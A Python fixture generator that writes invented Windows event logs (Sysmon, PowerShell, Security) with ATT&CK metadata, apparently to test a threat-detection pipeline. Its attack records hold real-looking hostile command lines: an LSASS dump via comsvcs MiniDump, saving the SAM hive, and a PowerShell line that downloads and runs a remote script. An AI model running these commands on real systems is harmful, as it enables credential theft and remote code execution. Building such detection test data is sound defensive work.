"""A small tree shaped like Security-Datasets, written from scratch: a few invented attacks and some ordinary activity,
with ATT&CK metadata, for the quick start and the end-to-end test. Nothing in it comes from a real system."""

from __future__ import annotations

import io
import json
import zipfile
from pathlib import Path
from typing import Any

import yaml

SYSMON = "Microsoft-Windows-Sysmon/Operational"
PS = "Microsoft-Windows-PowerShell/Operational"


def _p1(image: str, cmd: str, parent: str = "C:\\Windows\\explorer.exe") -> dict[str, Any]:
    return {
        "Channel": SYSMON,
        "EventID": 1,
        "Image": image,
        "CommandLine": cmd,
        "ParentImage": parent,
        "User": "LAB\\alice",
    }


NOISE = [
    _p1("C:\\Windows\\System32\\svchost.exe", "svchost.exe -k netsvcs -p", "C:\\Windows\\System32\\services.exe"),
    _p1("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer"),
    {
        "Channel": SYSMON,
        "EventID": 10,
        "SourceImage": "C:\\Windows\\system32\\svchost.exe",
        "TargetImage": "C:\\Windows\\system32\\lsass.exe",
        "GrantedAccess": "0x1410",
    },
    {
        "Channel": SYSMON,
        "EventID": 13,
        "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Audio",
        "Details": "C:\\Program Files\\Realtek\\rt.exe",
    },
    {
        "Channel": "Security",
        "EventID": 4624,
        "LogonType": "3",
        "LogonProcessName": "Kerberos",
        "AuthenticationPackageName": "Kerberos",
    },
    {"Channel": PS, "EventID": 4104, "ScriptBlockText": "Get-ChildItem C:\\Users -Recurse | Measure-Object"},
]

ATTACKS: list[tuple[str, str, str, str, list[dict[str, Any]]]] = [
    (
        "credential_access",
        "lsass_minidump",
        "LSASS dumped with comsvcs",
        "T1003.001",
        [
            _p1(
                "C:\\Windows\\System32\\rundll32.exe",
                "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 652 C:\\Users\\Public\\l.dmp full",
                "C:\\Windows\\System32\\cmd.exe",
            ),
            {
                "Channel": SYSMON,
                "EventID": 10,
                "SourceImage": "C:\\Windows\\System32\\rundll32.exe",
                "TargetImage": "C:\\Windows\\system32\\lsass.exe",
                "GrantedAccess": "0x1FFFFF",
            },
        ],
    ),
    (
        "credential_access",
        "sam_hive_saved",
        "SAM hive saved with reg.exe",
        "T1003.002",
        [
            _p1(
                "C:\\Windows\\System32\\reg.exe",
                "reg save HKLM\\SAM C:\\Users\\Public\\sam.save",
                "C:\\Windows\\System32\\cmd.exe",
            ),
        ],
    ),
    (
        "execution",
        "encoded_powershell",
        "Encoded PowerShell from Word",
        "T1059.001",
        [
            _p1(
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=",
                "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            ),
            {
                "Channel": PS,
                "EventID": 4104,
                "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a.ps1')",
            },
        ],
    ),
    (
        "persistence",
        "run_key_appdata",
        "Run key to AppData",
        "T1547.001",
        [
            {
                "Channel": SYSMON,
                "EventID": 13,
                "TargetObject": "HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                "Details": "C:\\Users\\alice\\AppData\\Roaming\\upd.exe",
            },
        ],
    ),
    (
        "discovery",
        "whoami_groups",
        "Account discovery with whoami",
        "T1033",
        [
            _p1("C:\\Windows\\System32\\whoami.exe", "whoami /groups", "C:\\Windows\\System32\\cmd.exe"),
        ],
    ),
]


def write(root: str | Path) -> dict[str, int]:
    """Write `root/atomic/windows/<tactic>/host/<name>.zip` and `root/atomic/_metadata/*.yaml`."""
    root = Path(root)
    meta = root / "atomic" / "_metadata"
    meta.mkdir(parents=True, exist_ok=True)
    events = 0
    for i, (tactic, name, title, technique, attack) in enumerate(ATTACKS, 1):
        folder = root / "atomic" / "windows" / tactic / "host"
        folder.mkdir(parents=True, exist_ok=True)
        evs = NOISE[: 2 + i] + attack + NOISE[2 + i :]
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr(f"{name}.json", "".join(json.dumps(e) + "\n" for e in evs))
        (folder / f"{name}.zip").write_bytes(buf.getvalue())
        events += len(evs)
        tech, _, sub = technique.partition(".")
        doc = {
            "title": title,
            "id": f"DEMO-{i:03d}",
            "platform": ["Windows"],
            "type": "atomic",
            "attack_mappings": [{"technique": tech, "sub-technique": sub or None}],
            "files": [{"type": "Host", "link": f"https://example.invalid/{name}.zip"}],
        }
        (meta / f"DEMO-{i:03d}.yaml").write_text(yaml.safe_dump(doc, sort_keys=False), encoding="utf-8", newline="\n")
    return {"datasets": len(ATTACKS), "events": events}
